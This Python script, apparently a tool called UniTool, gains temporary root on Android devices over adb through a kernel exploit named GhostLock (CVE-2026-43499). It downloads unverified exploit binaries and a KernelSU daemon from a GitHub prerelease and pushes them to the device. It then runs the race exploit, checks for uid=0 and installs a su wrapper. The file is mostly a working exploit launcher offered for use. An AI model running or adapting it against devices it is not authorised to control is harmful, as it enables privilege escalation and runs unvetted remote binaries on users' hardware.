#!/usr/bin/env python3
"""UniTool - Temporary Root over adb, no app required.

GhostLock (CVE-2026-43499) is the only path that works from adb: it is
unprivileged and self-rooting. DirtyFrag needs the app's IpSecManager ESP
session and cannot run from adb.

Flow: check compatibility -> fetch the kernel profile -> compile it (JVM)
-> push the binaries -> run the exploit -> verify root -> install a su wrapper.

Host requirements: Python 3.8+, adb in PATH, Java 11+ (profile compile only).
Device requirements: arm64, a kernel with an upstream GhostLock profile, and an
installed KernelSU-family manager when present - otherwise the standalone
ksud from the release is used, so no manager app is needed (adb shell gets
root by default through ksud late-load --allow-shell).

Usage:
  python unitool.py check
  python unitool.py run [--profile <kernel>.conf]
  python unitool.py su "<command>"
  python unitool.py clean
"""

import argparse
import io
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import time
import urllib.request
import zipfile

REPO = "ahksoft/Temp-root_UniTool"
RELEASE_TAG = "prerelease"
RELEASE_BASE = "https://github.com/%s/releases/download/%s" % (REPO, RELEASE_TAG)

DEVICE_BINARIES = ["temproot-cli", "ghostlock", "bootstrap"]
COMPILER_ZIP = "profile-compiler-libs.zip"
COMPILER_MAIN = "com.ghostlock.app.cli.ProfileCli"

PROFILE_LIST_API = ("https://api.github.com/repos/YuKongA/ghostlock-app/contents/"
                    "app/src/main/assets/kernel_profiles?ref=main")
PROFILE_RAW = ("https://raw.githubusercontent.com/YuKongA/ghostlock-app/main/"
               "app/src/main/assets/kernel_profiles/")
PRESETS = [
    "execution-tuning.conf",
    "execution-tcp-zerocopy.conf",
    "execution-select-stack.conf",
    "execution-multicast-waiter.conf",
]

MANAGER_PACKAGES = [
    "me.weishu.kernelsu",        # KernelSU
    "com.rifsxd.ksunext",        # KernelSU Next
    "com.sukisu.ultra",          # SukiSU Ultra
    "com.sukisu.kpm",            # SukiSU KPM
    "com.resukisu.resukisu",     # ReSukiSU
]

DEVICE_DIR = "/data/local/tmp/unitool"
UA = "UniTool"


def info(msg):
    print("[*] " + msg)


def warn(msg):
    print("[!] " + msg)


def fail(msg, code=2):
    print("[x] " + msg)
    sys.exit(code)


def fetch(url, binary=False, timeout=30):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        data = resp.read()
    return data if binary else data.decode("utf-8", "replace")


class Adb:
    def __init__(self, serial=None):
        self.serial = serial
        adb = shutil.which("adb")
        if not adb:
            fail("adb not found in PATH (install platform-tools)")
        self.bin = adb
        out = self.capture(["devices"])
        rows = [l for l in out.splitlines()[1:] if l.strip()]
        if not rows or not rows[0].endswith("device"):
            fail("no adb device connected (adb devices)")
        if len(rows) > 1 and not serial:
            fail("multiple devices attached; pass --serial <id>")

    def cmd(self, *args):
        base = [self.bin]
        if self.serial:
            base += ["-s", self.serial]
        return base + list(args)

    def run(self, *args, check=True):
        return subprocess.run(self.cmd(*args), check=check,
                              stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                              text=True).stdout

    def capture(self, *args, check=True):
        return subprocess.run(self.cmd(*args), check=check, capture_output=True,
                              text=True).stdout

    def shell(self, script, check=True):
        return self.run("shell", script, check=check)

    def stream(self, script):
        proc = subprocess.Popen(self.cmd("shell", script),
                                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                                text=True, errors="replace")
        for line in proc.stdout:
            sys.stdout.write(line)
        proc.wait()
        return proc.returncode

    def push(self, local, remote):
        self.run("push", local, remote, check=True)


def device_info(adb):
    info("reading device state")
    kernel = adb.shell("uname -r").strip()
    if not kernel:
        fail("cannot read kernel release (uname -r)")
    abi = adb.shell("getprop ro.product.cpu.abi").strip()
    model = adb.shell("getprop ro.product.model").strip() or "unknown"
    manufacturer = adb.shell("getprop ro.product.manufacturer").strip() or "unknown"
    release = adb.shell("getprop ro.build.version.release").strip() or "?"
    hooked = adb.shell("test -e /dev/tr && echo yes || echo no").strip() == "yes"
    return {
        "kernel": kernel,
        "abi": abi,
        "model": model,
        "manufacturer": manufacturer,
        "release": release,
        "hooked": hooked,
    }


def find_ksud(adb):
    """(manager, device ksud path) - both None when no manager is installed;
    the caller then falls back to the standalone ksud from the release."""
    info("looking for a KernelSU-family manager (provides ksud; optional)")
    packages = adb.shell("pm list packages 2>/dev/null")
    installed = [l.split(":", 1)[1].strip() for l in packages.splitlines()
                 if l.startswith("package:")]
    manager = next((p for p in MANAGER_PACKAGES if p in installed), None)
    if not manager:
        # Fallback: any installed package shipping libksud.so (forks rename less).
        out = adb.shell("ls /data/app/*/lib/arm64/libksud.so 2>/dev/null | head -1").strip()
        if out:
            return None, out
        warn("no KernelSU-family manager installed; the standalone ksud from\n"
             "    the release will be used instead (no manager app needed)")
        return None, None
    apk = adb.shell("pm path %s 2>/dev/null" % manager).strip()
    if apk.startswith("package:"):
        apk = apk[len("package:"):]
        libdir = os.path.join(os.path.dirname(apk), "lib", "arm64")
        for name in ("libksud.so", "ksud"):
            cand = "%s/%s" % (libdir, name)
            if adb.shell("test -f '%s' && echo yes || echo no" % cand).strip() == "yes":
                return manager, cand
    return manager, None


def upstream_profiles():
    data = json.loads(fetch(PROFILE_LIST_API))
    return [i["name"] for i in data if i.get("name", "").endswith(".conf")]


def download_profile(kernel, workdir):
    """Fetch the profile and its includes/presets; returns the local conf path."""
    profiles = upstream_profiles()
    name = kernel + ".conf"
    if name not in profiles:
        return None
    conf = os.path.join(workdir, name)
    with open(conf, "w", encoding="utf-8", newline="") as f:
        f.write(fetch(PROFILE_RAW + name))
    includes = []
    for line in open(conf, encoding="utf-8"):
        line = line.strip()
        if line.startswith("include "):
            includes.append(line[len("include "):].strip().strip('"'))
    for inc in includes:
        target = os.path.join(workdir, inc)
        if not os.path.isfile(target):
            with open(target, "w", encoding="utf-8", newline="") as f:
                f.write(fetch(PROFILE_RAW + inc))
    for preset in PRESETS:
        try:
            target = os.path.join(workdir, preset)
            if not os.path.isfile(target):
                with open(target, "w", encoding="utf-8", newline="") as f:
                    f.write(fetch(PROFILE_RAW + preset))
        except Exception:
            pass  # presets are optional
    return conf


def compiler_classpath(workdir):
    """Ensure the cross-platform compiler jars exist; returns a java -cp entry."""
    libs_dir = os.path.join(workdir, "compiler-libs")
    zpath = os.path.join(workdir, COMPILER_ZIP)
    if not os.path.isdir(libs_dir) or not os.listdir(libs_dir):
        os.makedirs(libs_dir, exist_ok=True)
        info("downloading profile compiler (%s)" % COMPILER_ZIP)
        data = fetch(RELEASE_BASE + "/" + COMPILER_ZIP, binary=True, timeout=120)
        with open(zpath, "wb") as f:
            f.write(data)
        with zipfile.ZipFile(zpath) as z:
            z.extractall(libs_dir)
    java = shutil.which("java") or os.path.join(
        os.environ.get("JAVA_HOME", ""), "bin", "java")
    if not java or not shutil.which(java):
        fail("Java 11+ required to compile the profile (JAVA_HOME or java in PATH)")
    return java, os.path.join(libs_dir, "*")


def compile_profile(conf, out, workdir):
    java, cp = compiler_classpath(workdir)
    info("compiling profile -> %s" % os.path.basename(out))
    res = subprocess.run([java, "-cp", cp, COMPILER_MAIN, conf, out],
                         stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    sys.stdout.write(res.stdout or "")
    if res.returncode != 0:
        fail("profile compilation failed")
    if not os.path.isfile(out):
        fail("compiler produced no output")


def ensure_binaries(workdir, force=False):
    """temproot-cli + ghostlock + bootstrap from the rolling prerelease."""
    dist = os.path.join(workdir, "dist")
    os.makedirs(dist, exist_ok=True)
    for name in DEVICE_BINARIES:
        dest = os.path.join(dist, name)
        if force or not os.path.isfile(dest):
            info("downloading %s from release %s" % (name, RELEASE_TAG))
            data = fetch("%s/%s" % (RELEASE_BASE, name), binary=True, timeout=120)
            with open(dest, "wb") as f:
                f.write(data)
            os.chmod(dest, os.stat(dest).st_mode | stat.S_IXUSR)
    return dist


def stage_device(adb, dist, glk1):
    adb.shell("mkdir -p %s" % DEVICE_DIR)
    for name in DEVICE_BINARIES:
        adb.push(os.path.join(dist, name), DEVICE_DIR + "/" + name)
    adb.push(glk1, DEVICE_DIR + "/" + os.path.basename(glk1))
    adb.shell("chmod 755 %s/*" % DEVICE_DIR)


def ensure_ksud(workdir, force=False):
    """standalone ksud from the rolling prerelease; embeds kernelsu.ko for
    every GKI KMI, so no KernelSU manager app is needed on the device."""
    dist = os.path.join(workdir, "dist")
    os.makedirs(dist, exist_ok=True)
    dest = os.path.join(dist, "ksud")
    if force or not os.path.isfile(dest):
        info("downloading ksud from release %s" % RELEASE_TAG)
        data = fetch("%s/%s" % (RELEASE_BASE, "ksud"), binary=True, timeout=120)
        with open(dest, "wb") as f:
            f.write(data)
        os.chmod(dest, os.stat(dest).st_mode | stat.S_IXUSR)
    return dest


def stage_ksud(adb, manager, ksud_src):
    dest = DEVICE_DIR + "/ksud"
    adb.shell("cp '%s' %s && chmod 755 %s" % (ksud_src, dest, dest))
    return dest


def device_has_root(adb):
    try:
        out = adb.shell("su -c id", check=False)
    except subprocess.CalledProcessError:
        return False
    return "uid=0" in out


def verify_root(adb, attempts=20):
    info("waiting for KernelSU to hand root to the shell")
    for i in range(attempts):
        time.sleep(1)
        if device_has_root(adb):
            info("root verified: " + adb.shell("su -c id").strip())
            return True
    return False


def install_su_wrapper(adb):
    """su wrapper for shell contexts; KernelSU grants adb shell by default."""
    adb.shell("printf '#!/system/bin/sh\\nexec /system/bin/su \"$@\"\\n' "
              "> %s/su && chmod 755 %s/su" % (DEVICE_DIR, DEVICE_DIR))


def cmd_check(args):
    adb = Adb(args.serial)
    d = device_info(adb)
    print("")
    print("* model: %s %s (Android %s)" % (d["manufacturer"], d["model"], d["release"]))
    print("* abi: %s" % d["abi"])
    print("* kernel: %s" % d["kernel"])
    print("* already hooked this boot: %s" % ("yes - reboot first" if d["hooked"] else "no"))
    print("")
    if d["abi"] != "arm64-v8a":
        warn("arm64 required; this device reports %s" % d["abi"])
    if d["hooked"]:
        warn("a run already hooked this boot; reboot before running again")
    dirtyfrag_branch = ".".join(d["kernel"].split(".")[:2])
    print("DirtyFrag (CVE-2026-43284): needs the Temporary Root app for the ESP")
    print("  session (kernel branch %s; module built for GKI 5.10-6.18). Not" % dirtyfrag_branch)
    print("  available without the app - skipped.")
    print("")
    info("checking GhostLock profile for this exact kernel")
    try:
        profiles = upstream_profiles()
    except Exception as e:
        warn("cannot reach the upstream profile list: %s" % e)
        profiles = None
    if profiles is not None:
        if d["kernel"] + ".conf" in profiles:
            print("GhostLock (CVE-2026-43499): SUPPORTED - upstream ships %s.conf" % d["kernel"])
        else:
            print("GhostLock (CVE-2026-43499): UNSUPPORTED - no profile for %s (%d profiles published)" % (d["kernel"], len(profiles)))
    else:
        print("GhostLock (CVE-2026-43499): check inconclusive (no network?)")
    manager, ksud = find_ksud(adb)
    if ksud:
        print("Manager: %s (ksud: %s)" % (manager or "unknown fork", ksud))
    else:
        print("Manager: none - run will stage the standalone ksud from the release")
    return 0


def cmd_run(args):
    adb = Adb(args.serial)
    d = device_info(adb)
    if d["abi"] != "arm64-v8a":
        fail("arm64-v8a required, device reports %s" % d["abi"])
    if d["hooked"]:
        fail("already hooked this boot - reboot the device and run again")

    workdir = os.path.abspath(args.workdir)
    os.makedirs(workdir, exist_ok=True)

    dist = ensure_binaries(workdir, force=args.refresh)

    info("resolving GhostLock profile for %s" % d["kernel"])
    conf = args.profile and os.path.abspath(args.profile)
    glk1 = None
    if conf and os.path.isfile(conf):
        base = os.path.splitext(os.path.basename(conf))[0]
        glk1 = os.path.join(workdir, base + ".glk1")
        compile_profile(conf, glk1, workdir)
    else:
        if conf:
            fail("profile not found: %s" % conf)
        conf = download_profile(d["kernel"], workdir)
        if not conf:
            fail("no upstream GhostLock profile for kernel %s - unsupported device" % d["kernel"])
        glk1 = os.path.join(workdir, d["kernel"] + ".glk1")
        compile_profile(conf, glk1, workdir)

    manager, ksud_src = find_ksud(adb)

    info("staging binaries to %s" % DEVICE_DIR)
    stage_device(adb, dist, glk1)
    if ksud_src:
        stage_ksud(adb, manager, ksud_src)
    else:
        ksud_local = ensure_ksud(workdir, force=args.refresh)
        adb.push(ksud_local, DEVICE_DIR + "/ksud")
        adb.shell("chmod 755 %s/ksud" % DEVICE_DIR)

    info("running GhostLock (CVE-2026-43499); the device may lag while the race runs")
    script = ("cd {dir} && GHOSTLOCK_HOME={dir} TMPDIR={dir} GHOSTLOCK_KSUD={dir}/ksud "
              "./temproot-cli ghostlock {dir}/{glk}").format(
                  dir=DEVICE_DIR, glk=os.path.basename(glk1))
    rc = adb.stream(script)

    if rc != 0:
        warn("GhostLock core exited with code %d - reboot before retrying" % rc)
        sys.exit(rc or 1)

    if not verify_root(adb):
        fail("exploit reported success but su did not come up; reboot and retry")

    install_su_wrapper(adb)
    print("")
    print("=== root is live ===")
    print("  su -c '<cmd>'            from adb shell: granted by default (no prompt)")
    print("  python unitool.py su id  same thing via this tool")
    print("  su wrapper installed at %s/su" % DEVICE_DIR)
    print("  Apps: KernelSU enforces per-app grants in the kernel; the manager app")
    print("        must allow them once (%s). No CLI can bypass that policy." % manager)
    print("  Rebooting clears everything (temporary root).")
    return 0


def cmd_su(args):
    adb = Adb(args.serial)
    command = " ".join(args.command).strip()
    if not command:
        fail("usage: python unitool.py su \"<command>\"")
    if not device_has_root(adb):
        fail("no root on this boot - run: python unitool.py run")
    sys.exit(adb.stream("su -c %s" % shlex_quote(command)))


def shlex_quote(s):
    return "'" + s.replace("'", "'\\''") + "'"


def cmd_clean(args):
    adb = Adb(args.serial)
    adb.shell("rm -rf %s" % DEVICE_DIR)
    info("removed %s from the device" % DEVICE_DIR)
    return 0


def main():
    ap = argparse.ArgumentParser(description="UniTool: Temporary Root over adb (GhostLock)")
    ap.add_argument("--serial", help="adb device serial when several are attached")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("check", help="device compatibility report")
    p.add_argument("--profile", help="use this .conf instead of the upstream list")
    p.set_defaults(fn=cmd_check)

    p = sub.add_parser("run", help="check, compile, push and run the exploit")
    p.add_argument("--profile", help="use this .conf instead of the upstream list")
    p.add_argument("--workdir", default=os.path.join(os.path.dirname(
        os.path.abspath(__file__)), "work"), help="cache dir (default: unitool/work)")
    p.add_argument("--refresh", action="store_true", help="re-download binaries")
    p.set_defaults(fn=cmd_run)

    p = sub.add_parser("su", help="run a command as root on the device")
    p.add_argument("command", nargs="*", help="command to run as root")
    p.set_defaults(fn=cmd_su)

    p = sub.add_parser("clean", help="remove staged files from the device")
    p.set_defaults(fn=cmd_clean)

    args = ap.parse_args()
    try:
        sys.exit(args.fn(args) or 0)
    except KeyboardInterrupt:
        sys.exit(130)


if __name__ == "__main__":
    main()
